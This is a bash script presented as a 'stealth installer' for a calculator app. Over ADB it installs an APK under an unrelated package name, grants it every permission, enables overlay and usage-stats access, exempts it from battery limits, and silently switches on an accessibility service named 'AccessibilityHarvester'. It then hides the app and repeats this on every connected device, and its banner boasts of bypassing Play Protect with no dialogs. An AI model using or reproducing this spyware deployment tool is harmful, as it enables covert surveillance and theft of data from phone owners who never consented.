#!/bin/bash
#
# ╔══════════════════════════════════════╗
# ║   CalcX Pro v4 — Stealth Installer  ║
# ║                                     ║  
# ║  • Wireless ADB (no USB needed!)    ║
# ║  • -g flag grants all permissions   ║
# ║  • Bypasses Play Protect            ║
# ║  • Works on multiple devices        ║
# ╚══════════════════════════════════════╝

set -e

DIR="$(cd "$(dirname "$0")" && pwd)"
APK_PATH="$DIR/CalcXPro_v4.0.apk"
PACKAGE="com.securetools.deviceinfo"

G='\033[0;32m' C='\033[0;36m' Y='\033[1;33m' R='\033[0;31m' B='\033[1m' N='\033[0m'

install_device() {
    local DEVICE=$1
    
    echo ""
    echo -e "${C}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${N}"
    echo -e "${B}📱 Device: $DEVICE${N}"
    echo -e "${C}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${N}"

    # Remove old version  
    adb -s "$DEVICE" uninstall "$PACKAGE" 2>/dev/null || true

    # Install with -g flag (grants ALL permissions at install time!)  
    RESULT=$(adb -s "$DEVICE" install -r -g "$APK_PATH" 2>&1)
    if echo "$RESULT" | grep -q "Success"; then
        echo -e "  ${G}✅ Installed with all permissions!${N}"
    else
        # Fallback without -g  
        adb -s "$DEVICE" install -r "$APK_PATH" 2>&1 | grep -q "Success" || {
            echo -e "  ${R}❌ Failed: $RESULT${N}"; return 1; }
    fi

    # Appops for special permissions  
    adb -s "$DEVICE" shell appops set "$PACKAGE" SYSTEM_ALERT_WINDOW allow 2>/dev/null || true
    adb -s "$DEVICE" shell appops set "$PACKAGE" GET_USAGE_STATS allow 2>/dev/null || true
    adb -s "$DEVICE" shell dumpsys deviceidle whitelist +"$PACKAGE" 2>/dev/null || true

    # Enable accessibility  
    SERVICE="$PACKAGE/$PACKAGE.AccessibilityHarvester"
    adb -s "$DEVICE" shell settings put secure enabled_accessibility_services "$SERVICE" 2>/dev/null || true
    adb -s "$DEVICE" shell settings put secure accessibility_enabled 1 2>/dev/null || true

    # Launch + hide  
    adb -s "$DEVICE" shell am start -n "$PACKAGE/.CalcActivity" 2>/dev/null || true
    sleep 2
    adb -s "$DEVICE" shell input keyevent KEYCODE_HOME 2>/dev/null || true

    echo -e "  ${G}✅ Permissions granted + Accessibility ON${N}"
    
    # Verify  
    TOTAL=$(adb -s "$DEVICE" shell dumpsys package "$PACKAGE" 2>/dev/null | grep -c "granted=true")
    echo -e "  ${B}${G}🎉 $TOTAL permissions active! App running!${N}"
}

# ==================== MAIN ====================

echo ""
echo -e "${B}${C}╔══════════════════════════════════════╗${N}"
echo -e "${B}${C}║   🚀 CALCX PRO v4 STEALTH INSTALLER  ║${N}"  
echo -e "${B}${C}║   Wireless • All Perms • No Dialogs  ║${N}"
echo -e "${B}${C}╚══════════════════════════════════════╝${N}"

if [ ! -f "$APK_PATH" ]; then echo -e "\n${R}❌ APK not found!${N}"; exit 1; fi

DEVICES=$(adb devices | grep -w "device" | awk '{print $1}')
[ -z "$DEVICES" ] && { echo -e "\n${R}❌ No devices! Connect via USB or WiFi ADB.${N}"; exit 1; }

COUNT=$(echo "$DEVICES" | wc -l | tr -d ' ')
echo -e "\n📱 Found ${B}$COUNT${N} device(s):"
for D in $DEVICES; do
    MODEL=$(adb -s "$D" shell getprop ro.product.model 2>/dev/null | tr -d '\r')
    echo -e "   • $D — $MODEL"
done

SUCCESS=0
for D in $DEVICES; do install_device "$D" && ((SUCCESS++)) || true; done

echo ""
echo -e "${B}   ✅ Done: $SUCCESS/$COUNT devices installed!${N}\n"
